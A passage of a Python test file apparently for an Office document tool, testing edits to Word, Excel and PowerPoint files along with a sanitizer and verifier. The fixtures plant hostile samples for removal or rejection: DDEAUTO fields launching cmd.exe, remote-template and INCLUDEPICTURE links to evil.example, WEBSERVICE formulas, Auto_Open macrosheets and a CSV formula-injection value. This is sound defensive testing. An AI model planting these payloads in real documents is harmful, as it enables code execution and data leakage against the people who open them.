                    b"<w:sectPr/>"
                    b"</w:body></w:document>"
                )
            zout.writestr(item, raw)
    doc_bytes = buf.getvalue()
    inspected = inspect_docx(doc_bytes)
    rev = next(b for b in inspected["blocks"] if b["content"] == "Revenue")
    rev_keep = next(b for b in inspected["blocks"] if b["content"] == "Revenue grew 10% - KEEP THIS")

    # Exact-match guard rejects substring mismatch ("Revenue" must NEVER match "Revenue grew 10% - KEEP THIS")!
    el_keep = LET.fromstring(b'<w:p xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:r><w:t>Revenue grew 10% - KEEP THIS</w:t></w:r></w:p>')
    with pytest.raises(ValueError, match="verification mismatch"):
        _verify_docx_block_match(el_keep, {"type": "text", "content": "Revenue"})

    # Delete Revenue and update Revenue grew 10% — Delta & SmartTagPara must stay completely untouched!
    mut, _ = mutate_docx(
        doc_bytes,
        [
            {"op": "delete_block", "block_id": rev["id"]},
            {"op": "update_paragraph", "block_id": rev_keep["id"], "text": "Revenue grew 12% - KEPT"},
        ],
        provenance=_prov(),
    )
    after = [b["content"] for b in inspect_docx(mut)["blocks"]]
    assert "Revenue" not in after
    assert "Revenue grew 12% - KEPT" in after
    assert "Delta" in after and "SmartTagPara" in after and "MoveFromPara" in after


def test_h5_purview_mip_labels_and_docmetadata_preserved_across_mutations():
    """H5: MSIP_Label_* custom properties and docMetadata/LabelInfo.xml survive Word, Excel, and PowerPoint mutations."""
    mip_custom = (
        b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        b'<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" '
        b'xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">'
        b'<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="MSIP_Label_1234_Enabled"><vt:lpwstr>true</vt:lpwstr></property>'
        b'<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="3" name="MSIP_Label_1234_Name"><vt:lpwstr>Highly Confidential</vt:lpwstr></property>'
        b'<property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="4" name="CustomerMatterId"><vt:lpwstr>M-9981</vt:lpwstr></property>'
        b'</Properties>'
    )
    label_info = b'<?xml version="1.0" encoding="UTF-8"?><clbl:labelList xmlns:clbl="http://schemas.microsoft.com/office/2020/mipLabelMetadata"><clbl:label id="1234" enabled="1"/></clbl:labelList>'

    def _inject_mip(zbytes: bytes) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(io.BytesIO(zbytes), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                raw = zin.read(item.filename)
                if item.filename == "docProps/custom.xml":
                    raw = mip_custom
                elif item.filename == "_rels/.rels":
                    raw = raw.replace(
                        b"</Relationships>",
                        b'<Relationship Id="rId99" Type="http://schemas.microsoft.com/office/2020/02/relationships/classificationlabels" Target="docMetadata/LabelInfo.xml"/></Relationships>',
                    )
                zout.writestr(item, raw)
            zout.writestr("docMetadata/LabelInfo.xml", label_info)
        return buf.getvalue()

    xl_base, _ = create_xlsx(title="M", tables=[{"name": "T", "columns": ["A"], "rows": [[1.0]]}], provenance=_prov())
    xl_mut, _ = mutate_xlsx(_inject_mip(xl_base), [{"op": "set_cell", "sheet": "Financial Model", "cell": "A7", "value": 2.0}], provenance=_prov())
    with zipfile.ZipFile(io.BytesIO(xl_mut), "r") as zf:
        assert "docMetadata/LabelInfo.xml" in zf.namelist()
        assert "Highly Confidential" in zf.read("docProps/custom.xml").decode("utf-8")
        assert "M-9981" in zf.read("docProps/custom.xml").decode("utf-8")
        assert "ConclaveSpaceId" in zf.read("docProps/custom.xml").decode("utf-8")

    doc_base, _ = create_docx(title="D", sections=[{"heading": "H", "text": "Hello"}], provenance=_prov())
    doc_mut, _ = mutate_docx(_inject_mip(doc_base), [{"op": "replace_text", "find": "Hello", "replace": "World"}], provenance=_prov())
    with zipfile.ZipFile(io.BytesIO(doc_mut), "r") as zf:
        assert "docMetadata/LabelInfo.xml" in zf.namelist()
        assert "MSIP_Label_1234_Name" in zf.read("docProps/custom.xml").decode("utf-8")

    ppt_base, _ = create_pptx(title="P", sections=[{"heading": "H", "bullets": ["Hi"]}], provenance=_prov())
    ppt_mut, _ = mutate_pptx(_inject_mip(ppt_base), [{"op": "replace_text", "find": "Hi", "replace": "Bye"}], provenance=_prov())
    with zipfile.ZipFile(io.BytesIO(ppt_mut), "r") as zf:
        assert "docMetadata/LabelInfo.xml" in zf.namelist()
        assert "MSIP_Label_1234_Name" in zf.read("docProps/custom.xml").decode("utf-8")


def test_replace_text_leaves_the_replacement_alone_when_it_contains_the_search_text():
    """Every place is replaced once: "5%" -> "5.5%" must not find the "5%" it has just written."""
    cases = [
        ("Revenue grew 5% to $10M", "5%", "5.5%", "Revenue grew 5.5% to $10M"),
        ("5% and 5%, then 5%", "5%", "5.5%", "5.5% and 5.5%, then 5.5%"),
        ("Revenue and Revenue", "Revenue", "Net Revenue", "Net Revenue and Net Revenue"),
        ("$10M", "$10M", "$10M (unaudited)", "$10M (unaudited)"),
        ("aXbXb", "Xb", "X", "aXX"),
    ]
    for text, find, replace, expected in cases:
        op = {"op": "replace_text", "find": find, "replace": replace}
        doc, _ = create_docx(title="T", sections=[{"heading": "H", "text": text}], provenance=_prov())
        doc, _ = mutate_docx(doc, [op], provenance=_prov())
        assert expected in [b.get("content") for b in extend_pages.parse_bundle(doc, {})["blocks"]]

        deck, _ = create_pptx(title="T", sections=[{"heading": "H", "bullets": [text]}], provenance=_prov())
        deck, _ = mutate_pptx(deck, [op], provenance=_prov())
        with zipfile.ZipFile(io.BytesIO(deck)) as zf:
            assert f"<a:t>{expected}</a:t>" in zf.read("ppt/slides/slide2.xml").decode("utf-8")


def test_replace_text_split_over_runs_is_replaced_once():
    """The same when Word or PowerPoint has cut the search text into runs."""
    from lxml import etree as LET
    from sandbox_mcp.office import (
        _NS_A,
        _NS_W,
        _splice_pptx_paragraph_replace,
        _splice_word_paragraph_replace,
    )

    for ns, splice in ((_NS_W, _splice_word_paragraph_replace), (_NS_A, _splice_pptx_paragraph_replace)):
        runs = "".join(f"<x:r><x:t>{t}</x:t></x:r>" for t in ("FY", "25 and F", "Y", "25."))
        p = LET.fromstring(f'<x:p xmlns:x="{ns}">{runs}</x:p>')
        assert splice(p, "FY25", "FY25E") == 2
        assert "".join(p.itertext()) == "FY25E and FY25E."


def test_h6_run_level_splicing_preserves_hyperlinks_drawings_and_comment_anchors():
    """H6: replace_text and add_tracked_deletion preserve hyperlinks, populated drawings, and comment anchors."""
    base_docx, _ = create_docx(title="Rich", sections=[{"heading": "H", "text": "x"}], provenance=_prov())
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_docx), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "word/document.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
                    b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" '
                    b'xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" '
                    b'xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><w:body>'
                    b"<w:p>"
                    b'<w:commentRangeStart w:id="7"/>'
                    b"<w:r><w:t>Exposure is $15M see </w:t></w:r>"
                    b'<w:hyperlink r:id="rId9"><w:r><w:t>filing</w:t></w:r></w:hyperlink>'
                    b'<w:r><w:drawing><wp:inline><wp:extent cx="914400" cy="914400"/>'
                    b'<wp:docPr id="1" name="ChartImg"/><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"/></a:graphic>'
                    b"</wp:inline></w:drawing></w:r>"
                    b'<w:commentRangeEnd w:id="7"/>'
                    b"</w:p><w:sectPr/></w:body></w:document>"
                )
            zout.writestr(item, raw)

    mut, _ = mutate_docx(
        buf.getvalue(),
        [
            {"op": "replace_text", "find": "$15M", "replace": "$18M"},
            {"op": "add_tracked_deletion", "paragraph_index": 0, "find": "Exposure is ", "author": "Ana"},
        ],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(mut), "r") as zf:
        xml_s = zf.read("word/document.xml").decode("utf-8")
    assert "$18M" in xml_s
    assert "hyperlink" in xml_s and "filing" in xml_s
    assert "ChartImg" in xml_s and "wp:inline" in xml_s
    assert "commentRangeStart" in xml_s and "commentRangeEnd" in xml_s
    assert "delText" in xml_s


def test_m2_m3_pptx_delete_slide_cleanup_charts_diagrams_and_notes_master():
    """M2 & M3: delete_slide purges confidential notes, media, charts, SmartArt diagrams & p14:sectionLst."""
    deck, _ = create_pptx(
        title="Deck",
        sections=[
            {"heading": "Public", "bullets": ["Safe info"], "notes": "Public note"},
            {"heading": "Secret", "bullets": ["Drop me"], "notes": "CONFIDENTIAL-NOTES-999"},
        ],
        provenance=_prov(),
    )
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(deck), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "ppt/presentation.xml":
                raw = raw.replace(
                    b"</p:presentation>",
                    b'<p:extLst><p:ext uri="{521415D9-36F7-43E2-AB2F-B90AF26B5E84}">'
                    b'<p14:sectionLst xmlns:p14="http://schemas.microsoft.com/office/powerpoint/2010/main">'
                    b'<p14:section name="S1"><p14:sldIdLst><p14:sldId id="256"/><p14:sldId id="258"/></p14:sldIdLst></p14:section>'
                    b"</p14:sectionLst></p:ext></p:extLst></p:presentation>",
                )
            elif item.filename == "ppt/slides/_rels/slide3.xml.rels":
                raw = raw.replace(
                    b"</Relationships>",
                    b'<Relationship Id="rId77" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/secret_chart.png"/>'
                    b'<Relationship Id="rId78" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/chart" Target="../charts/chart1.xml"/>'
                    b'<Relationship Id="rId79" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/diagramData" Target="../diagrams/data1.xml"/>'
                    b"</Relationships>",
                )
            zout.writestr(item, raw)
        zout.writestr("ppt/media/secret_chart.png", b"\x89PNG\r\n\x1a\nSECRET")
        zout.writestr("ppt/charts/chart1.xml", b'<c:chartSpace xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart"><c:v>SECRET-CHART-VALUE-42</c:v></c:chartSpace>')
        zout.writestr(
            "ppt/charts/_rels/chart1.xml.rels",
            b'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2011/relationships/chartStyle" Target="style1.xml"/></Relationships>',
        )
        zout.writestr("ppt/charts/style1.xml", b"<cs:chartStyle>CHART-STYLE-SECRET</cs:chartStyle>")
        zout.writestr("ppt/diagrams/data1.xml", b"<dgm:dataModel><a:t>SECRET-SMARTART-TEXT</a:t></dgm:dataModel>")

    cleaned, _ = mutate_pptx(
        buf.getvalue(),
        [
            {"op": "delete_slide", "slide_index": 2},
            {"op": "set_speaker_notes", "slide_index": 0, "notes": "Cover speaker note"},
            {"op": "set_speaker_notes", "slide_index": 1, "notes": "Updated public note"},
        ],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(cleaned), "r") as zf:
        names = set(zf.namelist())
        assert "ppt/media/secret_chart.png" not in names
        assert "ppt/charts/chart1.xml" not in names
        assert "ppt/charts/style1.xml" not in names
        assert "ppt/diagrams/data1.xml" not in names
        for nm in names:
            blob = zf.read(nm)
            assert b"CONFIDENTIAL-NOTES-999" not in blob, f"M2: deleted notes survived in {nm}"
            assert b"SECRET-CHART-VALUE-42" not in blob, f"M2: deleted chart survived in {nm}"
            assert b"SECRET-SMARTART-TEXT" not in blob, f"M2: deleted SmartArt survived in {nm}"
        pres_xml = zf.read("ppt/presentation.xml").decode("utf-8")
        assert 'id="258"' not in pres_xml, "M2: stale slide id left in p14:sectionLst"
        assert "notesMasterIdLst" in pres_xml
        assert "ppt/notesMasters/notesMaster1.xml" in names
    reparsed = extend_slides.parse_bundle(cleaned, {"includeNotes": True})
    all_text = "\n".join(b.get("content", "") for b in reparsed["blocks"])
    assert "Cover speaker note" in all_text and "Updated public note" in all_text


def test_m4_n4_excel_rename_remove_add_sheet_provenance_and_string_literal_preservation():
    """M4, N4, N10: Test rename+remove_sheet, rename-to-Provenance (no duplicates), rename+add_sheet(old),
    string-literal safety in formula rewrites, and dc:title preservation."""
    import os
    import tempfile

    from lxml import etree as LET

    wb = duke_sheets.Workbook()
    i1 = wb.add_sheet("Inputs")
    ws1 = wb.get_sheet(i1)
    ws1.set_cell("B2", 42.0)
    i2 = wb.add_sheet("Summary")
    ws2 = wb.get_sheet(i2)
    ws2.set_formula("B2", "=Inputs!B2*2")
    ws2.set_formula("B3", '=IF(Inputs!B2>0,"Inputs!","Other")')
    i3 = wb.add_sheet("Extra")
    wb.get_sheet(i3).set_cell("A1", "drop me")
    wb.remove_sheet(0)
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "user.xlsx")
        wb.save(p)
        with open(p, "rb") as fh:
            raw = fh.read()

    # Duplicate and illegal names rejected!
    with pytest.raises(ValueError, match="already exists"):
        mutate_xlsx(raw, [{"op": "rename_sheet", "sheet": "Inputs", "new_name": "summary"}], provenance=_prov())
    with pytest.raises(ValueError, match="illegal characters"):
        mutate_xlsx(raw, [{"op": "rename_sheet", "sheet": "Inputs", "new_name": "Bad/Name"}], provenance=_prov())

    # N4a + N4c: Rename Inputs -> Model Inputs, remove Extra, AND add a brand new sheet named Inputs!
    mut, meta = mutate_xlsx(
        raw,
        [
            {"op": "rename_sheet", "sheet": "Inputs", "new_name": "Model Inputs"},
            {"op": "remove_sheet", "sheet": "Extra"},
            {"op": "add_sheet", "name": "Inputs"},
            {"op": "set_cell", "sheet": "Inputs", "cell": "A1", "value": "Brand new Inputs sheet"},
            {"op": "freeze_panes", "sheet": "Model Inputs", "row": 1, "col": 1},
        ],
        provenance=_prov(),
    )
    assert meta["calculation"]["errors"] == 0
    wb2 = duke_sheets.Workbook.from_bytes(mut)
    assert "Extra" not in wb2.sheet_names
    assert "Model Inputs" in wb2.sheet_names and "Inputs" in wb2.sheet_names
    assert wb2.get_sheet("Summary").get_calculated_value("B2").as_number() == pytest.approx(84.0)
    assert wb2.get_sheet("Summary").get_calculated_value("B3").as_text() == "Inputs!", "N10: string literal must NOT be rewritten"
    assert wb2.get_sheet("Inputs").get_cell("A1").as_text() == "Brand new Inputs sheet"

    # N4b: Renaming a sheet to 'Provenance' when none exists must NOT produce duplicate <sheet name="Provenance">!
    mut_prov, _ = mutate_xlsx(
        raw,
        [{"op": "rename_sheet", "sheet": "Extra", "new_name": "Provenance"}],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(mut_prov), "r") as zf:
        wb_xml_root = LET.fromstring(zf.read("xl/workbook.xml"))
    sheet_names_xml = [el.get("name") for el in wb_xml_root.findall(".//{http://schemas.openxmlformats.org/spreadsheetml/2006/main}sheet")]
    assert len(sheet_names_xml) == len(set(sheet_names_xml)), f"N4b duplicate sheet names: {sheet_names_xml}"
    assert "Provenance" in sheet_names_xml and "Conclave Provenance" in sheet_names_xml

    # N4a: Removing the last remaining sheet raises ValueError (not IndexError)!
    one_sheet_wb = duke_sheets.Workbook()
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "one.xlsx")
        one_sheet_wb.save(p)
        with open(p, "rb") as fh:
            one_raw = fh.read()
    with pytest.raises(ValueError, match="cannot remove"):
        mutate_xlsx(one_raw, [{"op": "remove_sheet", "sheet": "Sheet1"}], provenance=_prov())


def test_m6_n5_macro_activex_dde_fields_and_no_dangling_rids_and_low_csv_export():
    """M6, N5 & Low: Strip VBA/ActiveX/OLE/attachedTemplate/DDEAUTO/INCLUDEPICTURE with zero dangling r:ids."""
    from lxml import etree as LET

    base_docx, _ = create_docx(title="MacroDoc", sections=[{"heading": "H", "text": "Hello"}], provenance=_prov())
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_docx), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "[Content_Types].xml":
                raw = raw.replace(
                    b"wordprocessingml.document.main+xml",
                    b"word.document.macroEnabled.main+xml",
                )
            elif item.filename == "word/document.xml":
                raw = raw.replace(
                    b"</w:body>",
                    b'<w:p><w:fldSimple w:instr="DDEAUTO c:\\windows\\system32\\cmd.exe /c calc"/></w:p>'
                    b'<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>'
                    b'<w:r><w:instrText> INCLUDEPICTURE "http://evil.example/leak.png" </w:instrText></w:r>'
                    b'<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
                    b'<w:p><w:r><w:object><o:OLEObject xmlns:o="urn:schemas-microsoft-com:office:office" '
                    b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" r:id="rId90"/></w:object></w:r></w:p>'
                    b"</w:body>",
                )
            elif item.filename == "word/_rels/document.xml.rels":
                raw = raw.replace(
                    b"</Relationships>",
                    b'<Relationship Id="rId88" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>'
                    b'<Relationship Id="rId89" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>'
                    b'<Relationship Id="rId90" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/ole1.bin"/>'
                    b"</Relationships>",
                )
            zout.writestr(item, raw)
        zout.writestr("word/vbaProject.bin", b"FAKE_VBA_MACRO")
        zout.writestr("word/activeX/activeX1.xml", b"<ocx/>")
        zout.writestr("word/embeddings/ole1.bin", b"FAKE_OLE")

    sanitized, _ = mutate_docx(buf.getvalue(), [{"op": "replace_text", "find": "Hello", "replace": "Clean"}], provenance=_prov())
    with zipfile.ZipFile(io.BytesIO(sanitized), "r") as zf:
        names = set(zf.namelist())
        assert "word/vbaProject.bin" not in names
        assert "word/activeX/activeX1.xml" not in names
        assert "word/embeddings/ole1.bin" not in names
        doc_xml = zf.read("word/document.xml").decode("utf-8")
        assert "DDEAUTO" not in doc_xml
        assert "INCLUDEPICTURE" not in doc_xml
        assert "rId90" not in doc_xml, "N5: dangling rId90 OLEObject reference must be stripped"
        rels_root = LET.fromstring(zf.read("word/_rels/document.xml.rels"))
        valid_rids = {el.get("Id") for el in rels_root}
        assert "rId88" not in valid_rids and "rId89" not in valid_rids and "rId90" not in valid_rids
        assert "macroEnabled" not in zf.read("[Content_Types].xml").decode("utf-8")

    # Low: CSV input and HTML table format in export_office_content + formula-escaped CSV output
    csv_bytes = b'Issuer,Note\nNorthwind,"=CMD|\' /C calc\'!A0\nline2"\n'
    exp_html = export_office_content(csv_bytes, filename="book.csv", table_format="html")
    assert "<table>" in exp_html["content"] and "Northwind" in exp_html["content"]
    exp_csv = export_office_content(csv_bytes, filename="book.csv", table_format="csv")
    assert "'=CMD" in exp_csv["content"]


def test_m7_bounded_total_inspect_output_for_large_pptx_and_xlsx():
    """M7 & Issue 5: Large multi-slide PowerPoint (with & without HTML), Word, and multi-sheet Excel
    inspections strictly respect total JSON budget <= MAX_INSPECT_JSON_BYTES."""
    import json

    from sandbox_mcp.office import MAX_INSPECT_JSON_BYTES

    big_sections = [
        {"heading": f"Slide {i}", "bullets": [f"Detailed narrative line {j} " + ("x" * 120) for j in range(12)]}
        for i in range(50)
    ]
    big_deck, _ = create_pptx(title="Huge Deck", sections=big_sections, provenance=_prov())
    insp_ppt = inspect_pptx(big_deck, export_html=False)
    assert insp_ppt["truncated"] is True
    assert len(json.dumps(insp_ppt, default=str)) <= MAX_INSPECT_JSON_BYTES
    insp_ppt_html = inspect_pptx(big_deck, export_html=True)
    assert insp_ppt_html["truncated"] is True
    assert len(json.dumps(insp_ppt_html, default=str)) <= MAX_INSPECT_JSON_BYTES

    big_doc, _ = create_docx(title="Huge Doc", sections=big_sections, provenance=_prov())
    insp_doc_html = inspect_docx(big_doc, export_html=True)
    assert insp_doc_html["truncated"] is True
    assert len(json.dumps(insp_doc_html, default=str)) <= MAX_INSPECT_JSON_BYTES

    big_sheets = [
        {"name": f"Sheet_{i}", "tables": [{"name": "T", "columns": ["K", "V"], "rows": [[f"Row {r} " + ("y" * 80), float(r)] for r in range(30)]}]}
        for i in range(25)
    ]
    big_xl, _ = create_xlsx(title="Huge Book", sheets=big_sheets, provenance=_prov())
    insp_xl = inspect_xlsx(big_xl)
    assert insp_xl["truncated"] is True
    assert len(json.dumps(insp_xl, default=str)) <= MAX_INSPECT_JSON_BYTES


def test_issue2_verify_office_output_invariants_rejects_hostile_executor_outputs():
    """Issue 2: verify_office_output_invariants blocks Excel 4.0 macrosheets/Auto_Open, x14 xm:f,
    connections.xml, table calculatedColumnFormula, Word attachedTemplate/frame/UNC-image/aFChunk, and forged provenance."""
    from sandbox_mcp.office import verify_office_output_invariants

    prov = _prov()
    xl_ok, _ = create_xlsx(title="Clean", tables=[{"name": "T", "columns": ["K", "V"], "rows": [["a", 1.0]]}], provenance=prov)
    verify_office_output_invariants(xl_ok, fmt="xlsx", expected_provenance=prov)

    def _tamper(zbytes: bytes, *, replace: dict[str, tuple[bytes, bytes]] | None = None, add: dict[str, bytes] | None = None) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(io.BytesIO(zbytes), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                if add and item.filename in add:
                    continue
                raw = zin.read(item.filename)
                if replace and item.filename in replace:
                    old_b, new_b = replace[item.filename]
                    raw = raw.replace(old_b, new_b)
                zout.writestr(item, raw)
            for k, v in (add or {}).items():
                zout.writestr(k, v)
        return buf.getvalue()

    # 1. Excel 4.0 macrosheet + Auto_Open
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, add={"xl/macrosheets/sheet1.xml": b'<xm:macrosheet xmlns:xm="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>'}),
            fmt="xlsx",
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, replace={"xl/workbook.xml": (b"</workbook>", b'<definedNames><definedName name="_xlnm.Auto_Open">Sheet1!$A$1</definedName></definedNames></workbook>')}),
            fmt="xlsx",
        )
    # 2. x14 extension <xm:f>
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, replace={"xl/worksheets/sheet1.xml": (b"</worksheet>", b'<extLst><ext><x14:cfRule xmlns:x14="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main" xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><xm:f>WEBSERVICE("http://evil")</xm:f></x14:cfRule></ext></extLst></worksheet>')}),
            fmt="xlsx",
        )
    # 3. xl/connections.xml
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(_tamper(xl_ok, add={"xl/connections.xml": b"<connections/>"}), fmt="xlsx")
    # 4. xl/tables/table1.xml calculatedColumnFormula
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, add={"xl/tables/table1.xml": b'<table xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><tableColumns><tableColumn id="1" name="A"><calculatedColumnFormula>WEBSERVICE("http://evil")</calculatedColumnFormula></tableColumn></tableColumns></table>'}),
            fmt="xlsx",
        )
    # 5. Forged provenance mismatch
    other_prov = DeliverableProvenance(space_id="sp_other", epoch=9, task_id="t_other", root_task_id="r_other")
    with pytest.raises(ValueError, match="provenance mismatch"):
        verify_office_output_invariants(xl_ok, fmt="xlsx", expected_provenance=other_prov)

    # 6. Word external attachedTemplate, UNC image, frame, aFChunk altChunk, unsafe hyperlinks,
    #    xlIntlMacrosheet, ui/extensibility, and AUTO_OPEN2 prefix!
    doc_ok, _ = create_docx(title="CleanDoc", sections=[{"heading": "H", "text": "Hi"}], provenance=prov)
    for rel_xml in (
        b'<Relationship Id="rId70" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>',
        b'<Relationship Id="rId71" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame" Target="https://evil.example/f" TargetMode="External"/>',
        b'<Relationship Id="rId72" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file://evil/share/img.png" TargetMode="External"/>',
        b'<Relationship Id="rId73" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="afchunk1.mht"/>',
        b'<Relationship Id="rId74" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="C:\\Windows\\System32\\calc.exe" TargetMode="External"/>',
        b'<Relationship Id="rId75" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="search-ms:query=secret" TargetMode="External"/>',
        b'<Relationship Id="rId76" Type="http://schemas.microsoft.com/office/2006/relationships/ui/extensibility" Target="../ribbon/r.xml"/>',
    ):
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(
                _tamper(doc_ok, replace={"word/_rels/document.xml.rels": (b"</Relationships>", rel_xml + b"</Relationships>")}),
                fmt="docx",
            )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                replace={
                    "xl/_rels/workbook.xml.rels": (
                        b"</Relationships>",
                        b'<Relationship Id="rId77" Type="http://schemas.microsoft.com/office/2006/relationships/xlIntlMacrosheet" Target="worksheets/sheet9.xml"/></Relationships>',
                    )
                },
            ),
            fmt="xlsx",
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                replace={
                    "xl/workbook.xml": (
                        b"</workbook>",
                        b'<definedNames><definedName name="AUTO_OPEN2">Sheet1!$A$1</definedName></definedNames></workbook>',
                    )
                },
            ),
            fmt="xlsx",
        )

    # 7. B1: Renamed xl/ -> q/ folder with WEBSERVICE formula, renamed word/ -> w2/ with DDEAUTO,
    #    AND ISO-Strict SpreadsheetML namespace worksheet with WEBSERVICE formula must ALL be rejected!
    q_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(xl_ok), "r") as zin, zipfile.ZipFile(q_buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            new_name = "q/" + item.filename[3:] if item.filename.startswith("xl/") else item.filename
            raw = raw.replace(b"xl/", b"q/")
            if new_name == "q/worksheets/sheet1.xml":
                raw = raw.replace(b"</sheetData>", b'<row r="99"><c r="A99"><f>WEBSERVICE("http://e")</f></c></row></sheetData>')
            zout.writestr(new_name, raw)
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(q_buf.getvalue(), fmt="xlsx")

    strict_sheet = (
        b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        b'<worksheet xmlns="http://purl.oclc.org/ooxml/spreadsheetml/main"><sheetData>'
        b'<row r="1"><c r="A1"><f>WEBSERVICE("http://strict.evil")</f></c></row>'
        b"</sheetData></worksheet>"
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, add={"xl/worksheets/sheet99.xml": strict_sheet}), fmt="xlsx"
        )

    w2_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(doc_ok), "r") as zin, zipfile.ZipFile(w2_buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            new_name = "w2/" + item.filename[5:] if item.filename.startswith("word/") else item.filename
            raw = raw.replace(b"word/", b"w2/")
            if new_name == "w2/document.xml":
                raw = raw.replace(b"</w:body>", b'<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc"/></w:p></w:body>')
            zout.writestr(new_name, raw)
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(w2_buf.getvalue(), fmt="docx")

    # 8. B2: Complex DDEAUTO wrapped inside w:ins, w:smartTag, inline w:sdt, w:hyperlink, and in comments.xml!
    dde_runs = (
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b"<w:r><w:instrText> DDEAUTO c:\\windows\\system32\\cmd.exe /c calc </w:instrText></w:r>"
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
    )
    for wrapped in (
        b'<w:p><w:ins w:id="9" w:author="A" w:date="2026-01-01T00:00:00Z">' + dde_runs + b"</w:ins></w:p>",
        b'<w:p><w:smartTag w:element="s">' + dde_runs + b"</w:smartTag></w:p>",
        b"<w:p><w:sdt><w:sdtContent>" + dde_runs + b"</w:sdtContent></w:sdt></w:p>",
        b'<w:p><w:hyperlink r:id="rId1">' + dde_runs + b"</w:hyperlink></w:p>",
    ):
        bad_doc = _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", wrapped + b"</w:body>")})
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(bad_doc, fmt="docx")
        # Also verify mutate_docx strips the wrapped DDEAUTO cleanly!
        cleaned_doc, _ = mutate_docx(bad_doc, [{"op": "replace_text", "find": "Hi", "replace": "Safe"}], provenance=prov)
        with zipfile.ZipFile(io.BytesIO(cleaned_doc), "r") as zf:
